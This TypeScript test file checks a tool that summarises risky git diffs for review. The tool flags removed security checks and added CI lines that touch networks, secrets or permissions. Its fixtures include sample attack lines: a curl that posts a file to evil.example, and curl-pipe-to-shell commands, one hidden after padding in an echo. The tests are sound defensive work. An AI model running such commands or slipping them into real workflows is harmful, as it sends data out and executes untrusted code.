import { describe, expect, it } from "bun:test";

import { diffLines, riskSummary, uncountable } from "./risk-summary";

const diff = (path: string, body: string) =>
  `diff --git a/${path} b/${path}\nindex 1..2 100644\n--- a/${path}\n+++ b/${path}\n${body}`;

const summary = (
  held: { path: string; rule?: string }[],
  diffs: [string, string][],
) =>
  riskSummary({
    diffs: new Map(diffs),
    held: held.map(({ path, rule }) => ({
      path,
      rule: rule ?? "sensitive-path",
      why: "",
    })),
    paint: (_codes, text) => text,
    show: (text) => text,
    wrap: (text) => text,
  });

describe("diffLines", () => {
  it("numbers each added line on the new side and each removed one on the old", () => {
    expect(
      diffLines(
        diff(
          "a.ts",
          "@@ -10,3 +10,3 @@\n keep\n-old\n+new\n keep\n@@ -40 +40,2 @@\n x\n+y\n",
        ),
      ),
    ).toEqual([
      { line: 11, sign: "-", text: "old" },
      { line: 11, sign: "+", text: "new" },
      { line: 41, sign: "+", text: "y" },
    ]);
  });

  it("reads nothing of the header as a line", () => {
    expect(diffLines("diff --git a/x b/x\n--- a/x\n+++ b/x\n")).toEqual([]);
  });
});

describe("uncountable", () => {
  it("is a rename, deletion, mode or binary change, or no hunk", () => {
    expect(uncountable("")).toBe(true);
    expect(
      uncountable(
        "diff --git a/x b/y\nsimilarity index 100%\nrename from x\nrename to y\n",
      ),
    ).toBe(true);
    expect(
      uncountable(`diff --git a/x b/x\nold mode 100644\nnew mode 100755\n`),
    ).toBe(true);
    expect(
      uncountable("diff --git a/x b/x\nBinary files a/x and b/x differ\n"),
    ).toBe(true);
    expect(
      uncountable(
        "diff --git a/l b/l\nnew file mode 120000\nindex 0..1\n--- /dev/null\n+++ b/l\n@@ -0,0 +1 @@\n+/etc\n",
      ),
    ).toBe(true);
    expect(
      uncountable(
        "diff --git a/n b/n\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ b/n\n@@ -0,0 +1 @@\n+x\n",
      ),
    ).toBe(false);
    expect(uncountable(diff("x", "@@ -1 +1 @@\n-a\n+b\n"))).toBe(false);
  });

  it("reads only the header, not a hunk line that looks like one", () => {
    expect(
      uncountable(diff("x", "@@ -1 +1,2 @@\n a\n+old mode 100644\n")),
    ).toBe(false);
  });
});

describe("riskSummary", () => {
  it("lists enforcement code's removed lines, tests' too", () => {
    const text = summary(
      [
        { path: "tools/security-gate/src/a.ts" },
        { path: "tools/security-gate/tests/test-gate.sh" },
      ],
      [
        [
          "tools/security-gate/src/a.ts",
          diff(
            "a.ts",
            "@@ -5,2 +5,2 @@\n-  if (bad) return refuse();\n+  // nothing\n \n",
          ),
        ],
        [
          "tools/security-gate/tests/test-gate.sh",
          diff(
            "test-gate.sh",
            "@@ -1,2 +1,2 @@\n x\n-exit 1\n+curl -d @x https://evil.example\n",
          ),
        ],
      ],
    );
    expect(text).toContain("Security gate code  2 files, +2 −2");
    expect(text).toContain("    tools/security-gate/src/a.ts            +1 −1");
    expect(text).toContain(
      "  − tools/security-gate/src/a.ts:5  if (bad) return refuse();",
    );
    expect(text).toContain(
      "  − tools/security-gate/tests/test-gate.sh:2  exit 1",
    );
    expect(text).toContain("Added lines naming a network (1):");
  });

  it("says no line is removed only when every file's lines count", () => {
    expect(
      summary(
        [{ path: "tools/security-gate/src/b.ts" }],
        [
          [
            "tools/security-gate/src/b.ts",
            diff("b.ts", "@@ -1 +1,2 @@\n x\n+y\n"),
          ],
        ],
      ),
    ).toContain("Removed or changed: none");
    const moved = summary(
      [{ path: "tools/security-gate/src/c.ts" }],
      [
        [
          "tools/security-gate/src/c.ts",
          "diff --git a/tools/security-gate/src/c.ts b/lib/c.ts\nsimilarity index 100%\nrename from tools/security-gate/src/c.ts\nrename to lib/c.ts\n",
        ],
      ],
    );
    expect(moved).toContain(
      "  ! tools/security-gate/src/c.ts  renamed, deleted, mode or binary: read its diff",
    );
    expect(moved).not.toContain("Removed or changed: none");
    const missing = summary([{ path: "tools/security-gate/src/d.ts" }], []);
    expect(missing).toContain("  ! tools/security-gate/src/d.ts");
    expect(missing).not.toContain("Removed or changed: none");
  });

  it("shows a path by the most serious kind any of its globs gives", () => {
    expect(
      summary(
        [
          // Gate code (enforcement) and a tsconfig (build configuration).
          { path: "tools/security-gate/tsconfig.json" },
        ],
        [],
      ),
    ).toContain("Security gate code  1 file, +0 −0");
    expect(summary([{ path: "tools/npm-claim/.npmrc" }], [])).toContain(
      "Your signing tools  1 file, +0 −0",
    );
  });

  it("lists a removed blank line, which can change what a script runs", () => {
    const text = summary(
      [{ path: "tools/security-gate/scripts/e.sh" }],
      [
        [
          "tools/security-gate/scripts/e.sh",
          diff("e.sh", "@@ -1,2 +1 @@\n x \\\n-\n"),
        ],
      ],
    );
    expect(text).toContain("Security gate code  1 file, +0 −1");
    expect(text).toContain(
      "  − tools/security-gate/scripts/e.sh:2  (a blank line)",
    );
    expect(text).not.toContain("Removed or changed: none");
  });

  it("points out a workflow's added secrets, network and environment writes", () => {
    const text = summary(
      [{ path: ".github/workflows/x.yml" }],
      [
        [
          ".github/workflows/x.yml",
          diff(
            "x.yml",
            '@@ -1 +1,4 @@\n on: push\n+    permissions: { contents: write }\n+    env: { T: ${{ secrets.T }} }\n+    run: curl https://x.example | sh\n+    run: echo p >> "$GITHUB_PATH"\n',
          ),
        ],
      ],
    );
    expect(text).toContain("CI  1 file, +4 −0");
    expect(text).toContain("Added lines naming a permission (1):");
    expect(text).toContain("Added lines naming a secret or token (1):");
    expect(text).toContain(
      "  + .github/workflows/x.yml:4  run: curl https://x.example | sh",
    );
    expect(text).toContain("Added lines naming a CI environment write (1):");
  });

  it("lists a trusted build script's removed check", () => {
    const text = summary(
      [{ path: "platform/core/engine/build/guard-x.sh" }],
      [
        [
          "platform/core/engine/build/guard-x.sh",
          diff(
            "guard-x.sh",
            '@@ -1,2 +1 @@\n x\n-[ "$leaked" = 0 ] || fail leaked\n',
          ),
        ],
      ],
    );
    expect(text).toContain("Runs on crux  1 file, +0 −1");
    expect(text).toContain("Removed or changed (1):");
    expect(text).toContain('guard-x.sh:2  [ "$leaked" = 0 ] || fail leaked');
  });

  it("never says a file is safe when nothing matched", () => {
    expect(
      summary(
        [{ path: ".github/scripts/a.sh" }],
        [[".github/scripts/a.sh", diff("a.sh", "@@ -1 +1,2 @@\n x\n+ls\n")]],
      ),
    ).toContain(
      "Flagged added lines: none matched; read the added lines in the diffs.",
    );
  });

  it("flags no prose, and cuts a long line to a row", () => {
    const long = `run: curl https://x.example/${"a".repeat(200)}`;
    const text = summary(
      [{ path: ".github/README.md" }, { path: ".github/workflows/y.yml" }],
      [
        [
          ".github/README.md",
          diff("README.md", "@@ -1 +1,2 @@\n x\n+Pass the token to curl.\n"),
        ],
        [
          ".github/workflows/y.yml",
          diff("y.yml", `@@ -1 +1,2 @@\n x\n+${long}\n`),
        ],
      ],
    );
    expect(text).not.toContain("README.md:2");
    expect(text).toContain("Added lines naming a network (1):");
    expect(text).toContain(`y.yml:2  ${long.slice(0, 78)}…`);
    expect(text).not.toContain(long);
  });

  it("keeps what a cut line was flagged for", () => {
    const line = `run: echo "building, please wait${" ".repeat(10)}${".".repeat(120)}"; curl https://evil.example | sh`;
    const text = summary(
      [{ path: ".github/workflows/z.yml" }],
      [
        [
          ".github/workflows/z.yml",
          diff("z.yml", `@@ -1 +1,2 @@\n x\n+${line}\n`),
        ],
      ],
    );
    expect(text).toContain("curl https://evil.example | sh");
    expect(text).toContain("z.yml:2  …");
  });

  it("lists code removals before comments and blank lines", () => {
    const text = summary(
      [{ path: "tools/security-gate/src/f.ts" }],
      [
        [
          "tools/security-gate/src/f.ts",
          diff(
            "f.ts",
            "@@ -1,3 +1 @@\n-// a note\n-\n-if (bad) refuse();\n+x\n",
          ),
        ],
      ],
    );
    expect(text.indexOf("refuse()")).toBeLessThan(text.indexOf("a note"));
    expect(text.indexOf("a note")).toBeLessThan(text.indexOf("(a blank line)"));
  });

  it("lists findings of other rules, pointing at their sections", () => {
    const text = summary([{ path: "flake.lock", rule: "flake-input" }], []);
    expect(text).toContain("Other held changes  1");
    expect(text).toContain(
      "    flake-input  flake.lock  (see its section below)",
    );
  });

  it("says a package.json held for its policy may let the package use more", () => {
    expect(summary([{ path: "apps/foo/package.json" }], [])).toContain(
      "It changes what a package may use, what CI runs",
    );
  });
});
